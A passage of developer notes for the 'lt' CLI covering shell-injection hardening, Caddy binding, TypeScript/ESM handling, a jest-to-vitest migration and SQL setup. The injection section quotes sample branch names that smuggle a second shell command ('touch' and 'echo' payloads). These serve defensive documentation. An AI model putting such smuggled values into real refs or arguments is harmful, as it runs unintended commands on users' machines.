- `CLAUDE_CONFIG_DIR` (`claude-cli.ts#getClaudeConfigDir`) counts for settings, cache and
  marketplace clones alike.

### `lt claude plugins` writes plugin shortcuts into the shell config, never shell text from a plugin <!-- Added: 2026-12-18 -->
`setupShortcuts` (`plugin-utils.ts`) turns a plugin's `shortcuts.json` into aliases in a managed
block per plugin (ADR-046, logic in `src/lib/plugin-shortcuts.ts`). The public marketplace takes
outside pull requests, so a plugin's file is untrusted input that lands in every team member's
`.zshrc`.

- **The line is built only by `renderShortcutLine`**, from fields `validatePluginShortcuts` checked
  (alias, `/<this plugin>:<command or skill>`, `~/…` workdir, `keepAwake`). Never add a field that
  is copied into the line as text. Every character class in those patterns is chosen so nothing in
  the line needs quoting; widen one only with a test that runs the result in a real shell.
- **`claude` stays a shell word inside a subshell.** `caffeinate -ims claude …` would start the
  binary from PATH and skip a `claude` function or alias (a gateway wrapper), and a `cd` outside a
  subshell moves the user's terminal. The real-shell tests in `plugin-shortcuts.test.ts` guard both.
- **Only lines between the block markers are lt's.** Nothing outside is changed; a name that is a
  program in PATH, a builtin, or defined outside the block is not set. An alias followed by a
  function of the same name stops zsh reading the rest of `.zshrc` (parse error).
- `schemas/shortcuts.schema.json` is the copy plugins put next to their file; its patterns are
  tested against the validator's constants.

### Never interpolate a value into `system.run` — use `execArgs` <!-- Added: 2026-10-19 -->
gluegun's `system.run` hands its string to `child_process.exec`, i.e. `/bin/sh` or `cmd.exe`.
Branch names, remote URLs, project paths and commit messages used to be interpolated into it,
from CLI flags (an AI agent under a global `lt …` permission rule supplies those) and from
`lt.config.*` files, which are read from every parent directory, so a cloned repository can
supply them. Git allows `;`, `|`, `$` and backticks in ref names, so even a name read back
from git output is not safe: a remote branch `feature/x;touch${IFS}PWNED` ran `touch` on
`lt git get feature/x`. An audit found ~25 such sites across `lt git *`, `fullstack init`,
the framework clones, `directus typegen` and `server permissions` (`exec("open \"…\"")`); the
first conversion pass missed four more (`rebase`/`reset` chains, `getFirstBranchCommit`,
`cli create`'s rename) because they were multi-line or `+`-concatenated, so a single-line grep for
`` run(`…${ `` does not find every site. `safeRef` does NOT make a value shell-safe (git accepts
`x;echo${IFS}PWNED>m;#` as a branch name); only the argument list does.
**Rules:**
- Run programs with `execArgs(cmd, args, { cwd })` (`src/lib/exec-args.ts`, `execFile`, no
  shell). Keep `system.run` only for a CONSTANT command string, and pass a directory as
  `{ cwd }`, never as `cd ${dir} &&`. Use `--` before positional URLs/paths where git accepts it.
- A program that may be an npm `.cmd` shim on Windows (npm/pnpm/npx, `bun`, global CLIs) cannot
  be `execFile`d: use `spawnArgs` (cross-spawn, async). The shim re-parses its arguments through
  cmd.exe, so values from flags/config go through `hasCmdShimHazard` first (`"`, `%`, line
  breaks). Never `spawnCmdSync` under a running spinner: it blocks Ctrl+C until the child exits.
- A ref passed as a positional git argument goes through `safeRef` (no leading `-`, no
  whitespace). It TRIMS: values from git output end in `\n`, which the old shell strings
  silently treated as end of command. The first draft did not trim, and `lt git get` broke on
  `git.getDefaultBranch()`; the fixture test in `git-commands.test.ts` caught it. It also
  STRINGIFIES: gluegun parses a digits-only positional as a number (`lt git create 2314 main`),
  and template strings had hidden that. Test validators with values from `parseParams`.
- A name used as one path segment (`--element`) goes through `isSafePathSegment`, an output
  path through `isPathInside` (`src/lib/safe-paths.ts`).
- Still shell strings, by design: the scaffolders' `cd ${projectDir} && git init …` (projectDir is
  `kebabCase(name)`, so `[a-z0-9-]` only) and constant package-manager commands.
- `lt npm reinit` is closed (after 1.51.1): `ncu` now runs via `spawnArgs`, and
  `buildReinitCommand` no longer takes a directory; the caller passes it as `{ cwd }`. `ncu` is
  the binary of the globally installed `npm-check-updates` (the command installs that package
  when `ncu` is missing). Never call it as `npx ncu`: without that global install it resolves
  the unrelated npm package named `ncu`.
- `lt mongodb collection-export` and `lt mongodb s3-restore` were the last sites (closed after
  1.51.2). They called a promisified `child_process.exec` DIRECTLY, not `system.run`, with
  `--mongoUri`, `--output`, `--database` and, in `s3-restore`, directory names read from the
  downloaded backup archive inside double quotes, where `$(…)` and backticks expand. Now
  `execFile` with argument lists, `find … | sort -u` became `findBsonDirectories`, and the
  collection name reaches mongosh's `--eval` as a JSON string literal, never as code.
  A search for `run(` misses such sites, and that miss let a "last gap" claim in this file be
  wrong once. How the current state was established (2026-10-19): every file that imports
  `child_process` was checked for `exec`/`execSync`/`execAsync` calls whose command contains an
  interpolation or is assembled in a variable; the only survivor is `src/lib/marker.ts`, which
  interpolates fixed paths under the user's own home. Repeat that audit before claiming the
  class is closed again.

### A scaffold must not inherit the template's agent memory <!-- Added: 2026-11-01 -->
`lt-monorepo`, `nest-server-starter` and `nuxt-base-starter` (also inside
`nuxt-base-template/`) versioned `.claude/agent-memory/`, and the clone carried it into
every new project, where `lt fullstack init`'s `git add .` put notes about the TEMPLATE
repo into the customer's initial commit. The base repos stopped versioning those notes
on 2026-11-01 (this repo too: `**/.claude/agent-memory` in `.gitignore`, deliberately
WITHOUT a trailing slash: the lt-memory plugin links the notes in from a private repo
as a symlink, git treats a symlink as a file, and `agent-memory/` matches directories
only, so the link would be committed). An older ref still has them, and a local
checkout used with `--*-copy` keeps them on disk as ignored files or as that symlink,
which the copy reproduces as a symlink. So `removeTemplateAgentMemory` (`src/lib/template-agent-memory.ts`)
runs after every clone and copy in `TemplateHelper` and after the lt-monorepo clone
in `fullstack/init.ts`. It walks the whole tree (skipping `node_modules`/`.git`),
never follows a symlink, and is **never** called on a `--*-link` target: that is the
developer's own checkout.
**A `--*-copy` source that is itself a symlink turned the copy into a link** (found in review,
2026-11-03): fs-jetpack checks the source root with `lstat` and copies a linked root as the
link, so `dest` WAS the developer's checkout, and the cleanup after the copy deleted that
checkout's agent notes, and, older than the cleanup, its `.git`. The source can come from
`lt.config.*` in any parent directory, so a cloned repository can supply both the value and
the committed link. `copyLocal` now copies `realpathSync(source)`, and the walk returns
without touching anything when its root is a link.
**The ignore rule itself is the template's, not the project's** (Kai's decision, 2026-11-03).
The base repos are public, so their `.gitignore` carries `**/.claude/agent-memory`; a generated
project is usually private and decides for itself whether to share its notes. So
`applyAgentNotesIgnorePolicy` (`src/lib/agent-notes-ignore.ts`) removes the rule from every
`.gitignore` of the new project unless it is public: `--public` keeps it, an interactive run without
the flag asks, a non-interactive one removes it. It runs in `lt fullstack init` (whole workspace),
`add-api` / `add-app` (the new sub-project only: the root `.gitignore` belongs to the existing
workspace) and `lt server create`, after scaffolding and before the first commit; it asks nothing
when no file carries the rule. `lt frontend nuxt` / `angular` are not wired: their templates carry
no rule, and Angular commits inside its helper. The edit works per paragraph: a paragraph of only
comments and agent-notes entries goes as a whole, one that ignores more (nuxt-base-starter's
`.claude/settings.local.json`) keeps its comment and loses only the entry. `--public` reads presence
as intent (keeping the rule publishes nothing), and a swallowed positional (`--public my-app`) is an
error, not a guess.

### A command that changes a project refuses flags it does not know <!-- Added: 2026-10-19 -->
gluegun/yargs-parser accepts any flag and the command never sees the typo. Plugin docs told
agents to run `lt fullstack convert-mode --skip-app`; the real flag is `--skip-frontend`, so
with `--noConfirm` the frontend was converted anyway. The three `convert-mode` commands now
build their allow-list from their own `help.options` (`findUnknownOptions`,
`src/lib/unknown-options.ts`, which also handles yargs' duplicate camelCase key) and exit 1
before touching anything. `__tests__/unknown-options.test.ts` checks that every flag a command
reads is declared in its `help`, or the command would refuse its own flag.

### `caddy validate` passing is not Caddy binding — macOS reserves low ports per address <!-- Added: 2026-10-19 -->
CLI 1.51.0/1.51.1 kept `lt dev` stacks off the LAN with a global `default_bind 127.0.0.1 [::1]`.
On macOS that broke every `lt dev` command: an unprivileged process may bind a port below 1024
only on the WILDCARD address (`0.0.0.0` / `::`), so `127.0.0.1:443` fails with `bind: permission
denied` (measured as a plain user on port 1001: Errno 13 for 127.0.0.1 and ::1, ok for 0.0.0.0 and
::). A running Caddy kept its old config because the reload failed; any restart would have failed
outright. The change had been "verified" with `caddy validate` and `caddy adapt`, which never bind.
**Rules:**
- Restrict access per site, not per listener: `@lt_remote not remote_ip 127.0.0.0/8 ::1` +
  `abort @lt_remote` in every block (`renderProjectBlock`). Measured with a throwaway Caddy on a
  high port: 127.0.0.1 and [::1] get the response, the LAN address an aborted connection.
- Verify a listener change by RELOADING a real Caddy, not by validating its config. The channel
  that failed was the bind; a check that never binds cannot see it.
- `lt dev doctor` said "all checks passed" through all of it: the old Caddy kept running, held
  :443 and answered on :2019, and its only config check was `caddy validate`. It now compares the
  daemon's loaded config (`GET :2019/config/`) with `caddy adapt` of the file
  (`compareLoadedConfig`) and FAILs on a difference, so any failed reload shows, whatever its cause.
  Keys are compared sorted (Caddy re-marshals what it stores, measured: only the key order
  differs), array order counts. It stays read-only, never "fix" it into a reload: that would apply
  a file the user may not want applied, and hide the error doctor is there to show. It also names
  a leftover 1.51.x `default_bind` line (`hasLegacyLoopbackBind`) as the cause.
- `migrateCaddyfile` (= `removeLegacyLoopbackBind` + `addLoopbackGuards`) runs on every
  Caddyfile write, so a broken machine heals with any `lt dev` command, and ALL managed blocks get
  the guard at once. The first fix only removed the line and guarded the block of the project
  being started, which left every other running stack reachable from the LAN until its own next
  `lt dev up` (found by a peer review: 0 guards in 18 blocks after the heal).
- Repair BEFORE checking the daemon (`prepareCaddy` in `lt dev up/test/tunnel`). A Caddy that the
  bad line kept from starting at all (reboot) made `caddyDaemonRunning` fail first, so the command
  stopped before it could heal anything. The service manager restarts Caddy once the file is
  fixed (`KeepAlive` / `Restart=on-failure`); `prepareCaddy` waits for that.
- `lt dev install` writes the stub only if the Caddyfile is absent (`ensureCaddyfile`). It used to
  overwrite the file on every run, dropping every project's routes, contrary to its own docs.

### A file the CLI writes into a TypeScript project must not inherit its tsconfig <!-- Added: 2026-10-24 -->
nest-server 12 moves projects to TypeScript 6 and recommends `module`/`moduleResolution:
nodenext`. The vendor-mode `migrations-utils/ts-compiler.js` used to call `tsNode.register`
with only `module: 'commonjs'` on top of the project's tsconfig. Against a nodenext tsconfig
that is TS5110, and ts-node reports option errors even with `transpileOnly`: every
`migrate:*` run failed, including the first step of `pnpm start`. Two more TypeScript 6 option
errors hit the same path: TS5011 (`outDir` without `rootDir`) and TS5107 (`moduleResolution:
node`, which ts-node's bundled defaults set once `skipProject` drops the project config).
**Rules:**
- A bootstrap that only strips types uses `skipProject: true` and sets every option it needs.
  `moduleResolution` depends on the TypeScript major: `bundler` from 6 (the 6 default for
  CommonJS), `node` below (5 accepts `bundler` only with ES output). Measured over TS 5.9.3 /
  6.0.3 x no / commonjs / nodenext tsconfig: all six load a decorated migration.
- Verify such a file by RUNNING it under the real compiler pair, never by reading it:
  `__tests__/vendor-ts-compiler.test.ts` loads the template under the CLI's own ts-node +
  TypeScript, with the old version as a counter-check that must fail with TS5110.
- **The vendored core runs from source** (nodemon dev server, `bin/migrate.js` before the
  first build): under ts-node up to nest-server 11, under the core's own SWC loader from 12. ts-node maps `./x.js` to `./x.ts` only with `experimentalResolver` and only
  through `require()`. A relative dynamic `import('./x.js')` in the core, which `nodenext`
  demands, therefore fails in every vendored project while nest-server's own vitest and tsc
  stay green. nest-server 12 dropped its two such imports and guards against new ones
  (`tests/unit/module-format-invariants.spec.ts`).
- **A vendored core is compiled with whatever `module` the project picked.** The nest-server
  12 pre-release failed under `module: commonjs` (2026-10-24): two `resolution-mode: 'import'`
  type imports described the ESM build, while commonjs emits their `import()` as `require()`
  and types it as the CJS build (TS2322 in `brevo.service.ts` and
  `core-ai-mcp-oauth.service.ts`). Fixed upstream before the release by deriving the types
  from the `import()` expression itself, and guarded there by `pnpm run typecheck:vendor`.
  That first fix then failed in a GENERATED project with TS2883: the starter emits
  declarations, the loader's inferred type had to be named in the `.d.ts`, and in a pnpm
  consumer (isolated `.pnpm/…` paths, unlike the framework repo's own tree) the only path to
  it was the exports-blocked `dist/cjs/…`. The check that counts is `pnpm run build` in a
  project `lt fullstack init` produced, not `tsc --noEmit` in the framework repo. When the
  CLI's vendor init fails to build, type-check the core under the project's tsconfig and
  BOTH module variants before suspecting the conversion.
- **From nest-server 12 the core brings its own loader** (`src/core/modules/migrate/helpers/ts-compiler.js`,
  SWC, migration guide §14) and ts-node may leave the project. The generated
  `ts-compiler.js` requires it and keeps it when the hook carries the
  `Symbol.for('lenne.tech/nest-server/ts-compiler')` marker: decided at runtime, not by
  version, so a later core update needs no heal. Only an older core, whose file at the same
  path merely re-exports `tsNode.register`, gets ts-node. `src/lib/framework-loader-path.ts`
  translates `node -r …/ts-compiler.js` in `nodemon*.json` and scripts between the npm and
  the vendor path, in both conversion directions.
- **Pre-release test without touching the CLI:** git rewrites clone URLs from the
  environment, so `scripts/test-vendor-init.sh` runs against local snapshots of unpushed
  base-repo work (commit the working tree into a scratch clone first; git clones commits,
  not working trees):
  `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0="url.file:///path/nest-server-snap.insteadOf"
  GIT_CONFIG_VALUE_0="https://github.com/lenneTech/nest-server.git" LT_IT_FRAMEWORK_UPSTREAM_BRANCH=develop
  bash scripts/test-vendor-init.sh vendor-both --keep`. Without the branch variable the conversion
  vendors the tag the starter pins, and a snapshot cloned from a local repository carries its tags,
  so it would silently vendor that old tag instead of the snapshot.
  `lt fullstack init` clones the starter WITHOUT a `.git` suffix
  (`https://github.com/lenneTech/nest-server-starter`), `lt server create` WITH one; insteadOf is a
  prefix match, so map both spellings, or the `.git` form becomes `<snapshot>.git`. nest-server
  itself is always cloned as `…/nest-server.git`: map exactly that. A rule for the bare
  `…/nest-server` also matches `…/nest-server-starter` and turns the starter clone into
  `<snapshot>-starter` (cost one run on 2026-10-26: "does not appear to be a git repository").

### Merging the framework's dependencies must also RAISE the shared pins <!-- Added: 2026-10-24 -->
`convertCloneToVendored` merged nest-server's dependencies into the starter's package.json with
`if (!(depName in deps))`: it added what was missing and left every shared pin on the starter's
version. The core is cloned from nest-server's GitHub default branch (`develop`), the starter
follows only after an npm publish, so the core is ahead after every framework push, and the
first vendor project after a major paired a core for NestJS 12 with `@nestjs/common` 11.2.7,
TypeScript 5.9 and vitest 4: 19 pins had to be raised by hand before `lt dev up`, `lt dev test`
or `pnpm run check` ran (smoke test, 2026-10-24).
**Rules:**
- `alignFrameworkPins` (`src/lib/align-framework-pins.ts`) applies the starter's `pnpm run
  update` rule (`extras/align-package-versions.mjs`), which vendor mode replaces with a stub, and
  nest-server's consumer gate (`scripts/check-consumer.mjs#alignConsumerPins`). Keep the three
  identical. Raise only, never lower, never add, never move. A framework `dependency` raises
  either section, a framework `devDependency` only the project's devDependencies: the project
  owns the better-auth pin, because api and app must resolve the same version.
- Raising a pin across a major takes that major's defaults with it. TypeScript 6 turns `strict`
  on, so `withExplicitStrictForTs6` adds `"strict": false` when TypeScript reaches 6 and
  `tsconfig.json` sets no `strict` (migration guide 11.43.x → 12.0.x, §2). An explicit value stays.
- **Which core is vendored (since 2026-10-25, the user's decision):** without
  `--framework-upstream-branch`, the `@lenne.tech/nest-server` version the cloned starter pins
  (`src/lib/vendor-upstream-ref.ts`), i.e. the combination the starter was released and tested
  with, and the version npm mode installs. Before, it was nest-server's GitHub default branch
  `develop`, i.e. pushed but unpublished work. A pin without an upstream tag (the starter already
  names an unreleased version) falls back to the default branch with a warning; an explicit ref
  never falls back. Testing unreleased framework work (the smoke test, a local snapshot) therefore
  needs `--framework-upstream-branch develop` (`LT_IT_FRAMEWORK_UPSTREAM_BRANCH` in
  `scripts/test-vendor-init.sh` and `scripts/test-frontend-vendor-init.sh`). Do not pin a version
  in a test script instead: `init-both-vendor` pinned `11.24.3` from 1.11.0 until 2026-10-26, so it
  paired a half-year-old core with the current starter, whose `config.env.ts` imports
  `resolveSmtpSecure`. That produced 21 red tests in `config.env.spec.ts`, and since the step is soft,
  nobody noticed. A version that was current when it was written turns into exactly this mismatch.

### The CLI serves nest-server 11.x AND 12.x — decide by what the framework ships <!-- Added: 2026-10-24 -->
Kai's requirement: every command keeps working for projects on nest-server 11.x and on 12.x.
Never assume the newest framework; detect the feature in the project's framework root
(`getFrameworkRootPath`: `node_modules/@lenne.tech/nest-server` in npm mode, `src/core` in vendor
mode, which has no package version to read). Current switches, each tested on both majors:
- `migrations-utils/ts-compiler.js`: the core's SWC loader when its hook carries the marker, else
  ts-node (see "A file the CLI writes into a TypeScript project must not inherit its tsconfig").
- `Server#importLine('GraphQLUpload')`: `import { GraphQLUpload } from '<framework>'` when
  `common/scalars/upload.scalar` exists (12+, keeps scalar and multipart middleware on one
  graphql-upload copy), else `import GraphQLUpload = require('graphql-upload/GraphQLUpload.js')`.
  Never `import * as GraphQLUpload`: TypeScript 6 cannot switch esModuleInterop off, the
  namespace import becomes an `__importStar` copy that is no `GraphQLScalarType`, `tsc` stays
  green and the GraphQL boot fails with `Cannot determine a GraphQL input type`.
- `withExplicitStrictForTs6`: only when the project's TypeScript is >= 6.
- Flatten-fix (`src/lib/vendor-flatten.ts#flattenRootIndexSpecifier`): nest-server 12 writes every
  relative specifier with its extension (`'../../../index.js'`), 11 the directory form (`'../../..'`).
  The old exact match missed the 12 spelling: TS2307 in `core-persistence-model.interface.ts` and a
  failing `pnpm run build` in every 12 vendor project (2026-10-26). The `./core/` prefix strips
  never had that problem.
- Dev start (`src/lib/dev-start-loader.ts#toCoreLoaderCommand`): the same `./x.js` specifiers make
  the starter's `ts-node -r tsconfig-paths/register src/main.ts` die with `Cannot find module
  './core.module.js'` on a vendored 12 core. ts-node never runs in build, `migrate:*` (SWC loader
  via `ts-compiler.js`) or vitest, so every other check stayed green. When the vendored core ships
  `ts-compiler.cjs` (12+), the conversion moves `nodemon*.json#exec` and the ts-node scripts to
  `node -r ./src/core/modules/migrate/helpers/ts-compiler.js`; an 11 core keeps ts-node, which works
  there. Step 8c of `scripts/test-vendor-init.sh` starts the dev server and requires an answer on
  `/health-check`, because that was the only path no step exercised (found by the nest-server
  session's review, 2026-10-26).

**Generated relative imports stay extensionless while a project is CommonJS.** nest-server 12's
core is valid as CommonJS and ESM and carries `.js` on every relative specifier, and the question
came up whether the generators could simply always write `.js` too. Measured 2026-10-26: `tsc`
(`module: commonjs`, `moduleResolution: bundler`) accepts `import … from './b.js'` for a `b.ts`,
but ts-node 10.9.2 fails at runtime with `Cannot find module './b.js'`, with and without the
experimental resolver env var. nest-server-starter 11.x runs its dev server as
`ts-node -r tsconfig-paths/register src/main.ts`, so an always-`.js` generator would break every
11.x project while `tsc` stays green. `.js` belongs only in projects that need it
(`"type": "module"`).

Generated file properties (`File`/`FileInfo`/`Upload`) are `GraphQLUpload` in inputs and
`CoreFileInfo` in the model. `getInputFieldType` used to force the model type onto inputs too,
and `CoreFileInfo` is an `@ObjectType()`: every GraphQL/Both project with a file property failed
at boot. Measured 2026-10-24 on npm and vendor x 11.43.3 and 12.0.0 (12 from a packed snapshot):
`tsc` 0 errors and a booting server in all four, REST projects included.

### ES modules: `lt server convert-esm`, ESM-aware generators and vendoring <!-- Added: 2026-10-26 -->
nest-server 12.0.0 is an ES module package, and nest-server-starter switches to ESM after the
12.0.0 publish (the user's decisions). CommonJS projects keep working through `require(esm)`. The
CLI therefore serves both formats, decided per project by `package.json#type`
(`src/lib/esm-generated-files.ts#isEsmProject`):
- **`lt server convert-esm`** (`src/commands/server/convert-esm.ts`, orchestration in
  `src/lib/esm-convert.ts`) applies the migration guide's §17 steps, built from single
  ts-morph/jsonc transforms, each with its own suite: `esm-specifiers`, `esm-commonjs-syntax`,
  `esm-type-imports` (TS1272), `esm-commonjs-module` (migrations-utils), `esm-config`. Exact
  rewrites only (the user chose "own ts-morph logic" over ts2esm). What has no exact rewrite is
  REPORTED with file:line and exit 1 (the user's decision): `esm-import-cycles` (a decorated
  declaration typed with a class from the same cycle, which throws `Cannot access 'X' before
  initialization`) and `esm-cjs-named-imports`. The latter does not guess which names a CommonJS
  package exposes. It emits each file with the ESM settings, so only imports that survive TS
  elision count, and then asks Node by importing the package from the project dir. Measured:
  `import { Connection } from 'mongoose'` in the starter's `file.service.ts`, invisible to every
  test, fatal at start. `esm-verify` ends every run with build, start of the BUILT server,
  `migrate:list` and dev start. All steps are idempotent, so a second run after hand fixes
  re-checks the project. Measured 2026-10-26 on the starter + a nest-server 12 tarball, npm and
  vendor: one finding (`Connection`), after the fix all four checks green, and the project's own
  358 unit + 125 e2e tests and `typecheck:tests` green.
- **The vendor migration store in ESM** loads the helper through `createRequire`, never `import`:
  the migrate CLI loads the store with `require()`, and `require(esm)` skips the loader's ESM
  hooks. An `import` of the vendored TypeScript failed with `Cannot find module
  …/src/core/index.js`; the loader's require hook compiles it, and in the image `require(esm)`
  loads the compiled helper. `migrations-utils/ts-compiler.js` (CommonJS) is removed in ESM
  vendor projects, and the scripts name `./src/core/modules/migrate/helpers/ts-compiler.js`,
  which nest-server keeps CommonJS through `helpers/package.json`. `healVendorTsCompiler` skips ESM
  projects for the same reason. Both files are replaced/removed only when they are BYTE-EXACT lt's
  templates (`isLtVendorFile`). The first version matched on `require('./ts-compiler')` alone, and
  the review found 20 real vendored stores with that line, 4 of them without a `mongo-uri.js` (own
  URI logic, own helper resolution). The replacement dropped their logic and imported a file they do
  not have: `migrate:*` dead, and with `--skip-verify` the command even reported success. A
  project's own store is now left alone and reported.
- **`esm-commonjs-module` leaves a file alone that already has ESM syntax or its own `require`.**
  The first version turned the deliberate `createRequire` require of that very store back into
  an `import` on the second run (caught by the re-run, not by a test, so now pinned by one).
- **Generators** call `finishGeneratedImports` after writing, which gives relative imports in an
  ESM project their extension (`../../../core/index.js` in vendor mode). `ensureImportLine` treats
  `X` and `X/index.js` as one module (`sameModule`), or `addProp` would add a second declaration.
  The resolver template imports `type ServiceOptions` inline. TS1272 accepts the inline form under
  `isolatedModules` (measured), it is correct in CommonJS too, and `splitTypeImports` uses it as well.
- **Vendoring an ESM starter** (`convertCloneToVendored`) ends with the file-level ESM steps
  (`analyze: false`; the starter is valid ESM, only the CLI's own rewrites need them): measured on
  a self-built ESM starter, `convert-esm --dry-run` afterwards finds 0 changes and the project
  builds, starts, migrates (also compiled, as in the image) and passes its suites, generators
  included.
- `bin/package.json` (`{ "type": "commonjs" }`) is copied next to `bin/migrate.js`. `convert-mode
  --to npm` removes it only in exactly that shape (`isCommonJsScopeMarker`).
- From nest-server 12.8.7 a second shim sits there: `bin/check-unified-field-types.js` (the
  `@UnifiedField` SWC-vs-tsc type check, package bin `nest-check-unified-field-types`). The
  starter names that bin only in `check:unified-field-types`; `check:raw` / `check:fix` /
  `check:naf` call the script by name. The conversion copies the file when the clone has it and
  points only that script at `node ./bin/check-unified-field-types.js`; with an older core it
  removes the script and its `&&` links (`src/lib/unified-field-types-script.ts`). `--to npm`
  reverts the value and deletes the file.

### A generated test has to RUN, not only compile <!-- Added: 2026-10-25 -->
`lt server test` wrote a test that signed users up through the GraphQL `signUp` mutation and
deleted them through `deleteUser`. No project the CLI creates today has either path: sign-up
runs through Better Auth, and a REST project has no GraphQL at all. `tsc` stayed green, because
`testHelper.graphQl({ name: 'signUp' })` type-checks against any schema. So
`scripts/test-vendor-init.sh` passed, and only its soft `pnpm test` step printed a warning nobody
acted on. The template (`src/templates/nest-server-tests/tests.e2e-spec.ts.ejs`) now mirrors
nest-server-starter's `tests/project.e2e-spec.ts`: IAM REST sign-up and sign-in, the
`TestHelper`, and cleanup through the database. Step 8b of the integration script RUNS the
generated spec and fails the scenario when it fails. `serverTestModuleImports` reads
`server.module.ts` from the AST and falls back to `[ServerModule]` when the project does not
export `imports`. When the starter changes its test pattern, the template follows.

### jest → vitest, and ESLint without import-x <!-- Added: 2026-11-03 -->
GHSA-g3hv-75wg-m249 (minimatch, via `eslint-plugin-import-x`) and GHSA-gcqx-w48m-w2h4 (deepmerge,
via `jest-config`) had no fix the consumer could use, so the tools went instead (Kai's decision:
raise or remove, no allowlist). ESLint stays: `perfectionist` carries the sorting conventions this
file relies on, and oxlint's JS-plugin support is alpha. `eslint.config.mjs` holds the rules of
`@lenne.tech/eslint-config-ts` 2.3.0 minus import-x, markdown, yml and jsonc. Tests run on vitest
5 (`vitest.config.mts`, Node >= 22.12, hence Node 22 in CI); `npm run typecheck:tests` takes over
the type check ts-jest did and runs in `build` before the tests.

**The trap that cost real data: ES module order.** vitest evaluates every import of a file before
its first statement; ts-jest kept statements where they were written. Six suites set
`LT_DEV_REGISTRY_PATH` / `LT_DEV_CADDYFILE` between their imports, for modules that read the path
at import time (`dev-state.ts`, `caddy.ts`). The first full vitest run therefore wrote test
fixtures into the developer's real `~/.lenneTech/projects.json` and `~/.lenneTech/Caddyfile`. Both
were restored the same day (the Caddyfile rebuilt from the config Caddy still served, verified with
`caddy adapt`; the registry from the content a failing assertion had printed, one entry lost).
**Rules:**
- `__tests__/support/isolate-user-state.setup.ts` is the FIRST setup file and points every
  per-user path the CLI knows (registry, Caddyfile, session salt, `LT_CONFIG_DIR`, permission
  ledger, marketplace config, `CLAUDE_CONFIG_DIR`) at a temp dir before any import.
  `__tests__/test-isolation.test.ts` fails when a module resolves one of them outside temp. A new
  per-user file gets its override there before its first test.
- A suite that wants its own path in place before an import uses `await vi.hoisted(async () => …)`.
- Before the first run of a converted or new suite that writes state, checksum the real files it
  could reach and compare afterwards. That is how this incident was bounded.
- The integration scripts (`scripts/test-{vendor-init,frontend-vendor-init,incremental-fullstack}.sh`)
  run the real `lt fullstack init`, which registers every new project with `lt dev`. They export
  `LT_DEV_REGISTRY_PATH` into their work dir; before that, each release run left its scenarios in
  the developer's `~/.lenneTech/projects.json`, pointing at deleted `/tmp` directories.

Smaller differences the conversion hit, each fixed in place:
- A builtin's CommonJS object (`require('child_process').spawn = fake`, `vi.spyOn(fs, 'chmodSync')`)
  no longer reaches code that imports the builtin as an ES module until `syncBuiltinESMExports()`
  runs (`cloudflared.test.ts`, `dev-env-bridge.test.ts`).
- `require('../src/…')` cannot load a `.ts` file under vitest; those became namespace imports. The
  untyped `require` had hidden a real type error in `dev-prune.test.ts`.
- `jest.requireActual` became `importOriginal` in the `vi.mock` factory.
- The signal guard keeps its state on `process`: vitest loads a fresh copy of every module per test
  file, so module-level state would wrap `process.kill` once per file and lose the refusals.
- `dev-log-tail.test.ts` spun 60 s on the real clock with an instant `sleep`; jest's timeout timer
  never got a turn, so it passed. vitest stopped it at 60 s. The budget is 200 ms now.
- vite's `mergeConfig` CONCATENATES arrays. `vitest.manual.config.mts` used it at first, and
  `npm run test:manual` collected all 110 regular suites next to the 2 manual ones. It spreads
  `base.test` now; `test-isolation.test.ts` pins its `include`.
- `@types/jest` used to hand the editor its globals: the root `tsconfig.json` covers only `src/`, so
  VS Code checks a test file in an inferred project, which loads every `@types/*` package. vitest
  ships no such package, so `__tests__/tsconfig.json` extends `tsconfig.test.json` for the editor.
  vite also reads that file for its transform, hence the explicit `useDefineForClassFields: false`
  (the root config's es6 target implied it; `es2022` would switch class fields to define semantics).

### A SQL database has to be created, not just named, and `pg` in the dependencies is not SQL <!-- Added: 2026-11-04 -->
Until this change `lt dev` gave every stack its own MongoDB database and NOTHING for a project on
PostgreSQL / MySQL / MariaDB (nest-server 12.1+): it exported `DATABASE_URL`, which nest-server never
reads (its SQL connection is `database.url` / `database.ownerUrl`, merged from `NSC__DATABASE__URL` /
`__OWNER_URL`). Dev, `-test`, every shard and every ticket ran against the one database the
configuration named, and the CLAUDE.md block still said `mongodb://` (found by the nest-server
session, 2026-11-04). `src/lib/dev-sql.ts` closes it. What it had to get right:
- **Detection reads the URL the API would use, never a dependency.** TurboOps depends on `pg` for its
  CrowdSec database and runs nest-server on MongoDB; exporting `NSC__DATABASE__URL` there would move
  its framework models onto SQL. Order mirrors nest-server: shell → API `.env` (nest-server loads it
  via dotenv, which never overrides an existing variable, so `lt dev`'s export wins) → `database`
  literal in `config.env.ts`, read from the AST so the starter's commented-out example does not count.
  Verified against nest-server's own `getEnvironmentConfig`: both variables land in
  `database.url` / `.ownerUrl` whether the config holds a string or an object, `sqlEngine` survives.
- **nest-server-starter's PostgreSQL variant has no URL to find** (DEV-3851, 2026-11-27):
  `PROJECT_SQL_ENGINE` (or `NSC__DATABASE__SQL_ENGINE` alone) switches it, and `localDatabase()`
  builds both URLs from `LOCAL_POSTGRES` and the `local` block's `dbName`. Up to 1.60.2 that read as
  MongoDB, and every stack, `lt dev test` (`NODE_ENV=local`) included, ran on the developer's
  `<project>-local` (found in BNE, DEV-4429). `readConfigDatabase` reads the three names (the
  starter documents them as a contract in its JSDoc above `PROJECT_SQL_ENGINE`; a cross-repo test
  in `dev-sql.test.ts` reads the sibling checkout). URLs from the environment win, never half from
  each. MongoDB stays as the extra source only when `database.models` routes a model to
  `mongoose`: the starter drops an exported `NSC__MONGOOSE__URI` otherwise. An engine only the
  environment names is exported as `NSC__DATABASE__SQL_ENGINE` (a worktree has no `.env`). A
  project with none of the names keeps the detection above.
- **One local PostgreSQL server per machine, one database per stack** (Kai's decision,
  2026-11-30), as with the local mongod on 27017: `LOCAL_POSTGRES` names the same port (5433) and
  roles in every project, and `lt dev up` creates each stack's database, the base stack's included.
  The starter's compose service creates only the databases in `POSTGRES_APP_DATABASES`, and only
  on the first start of its volume; `lt fullstack init` / `lt server create` rename that list
  together with `dbName` (`starter-db-names.ts`, same function for both, a sibling test checks the
  starter's two files agree). Without the rename the init script created `nest-server-starter-local`,
  which no project uses, and `pnpm run start` without `lt dev` found no database.
- **`lt deployment create` refuses an API on SQL** (Kai's decision, 2026-11-30): the TurboOps
  deployment stays MongoDB only. `docker stack` rejects Compose profiles, TurboOps sends only the
  compose file (the starter's roles script cannot be mounted), and no existing project deploys the
  PostgreSQL variant there. The MongoDB checklist would have told such a project to set
  `NSC__MONGOOSE__URI`, which connects a MongoDB it does not use, while the API refuses to start
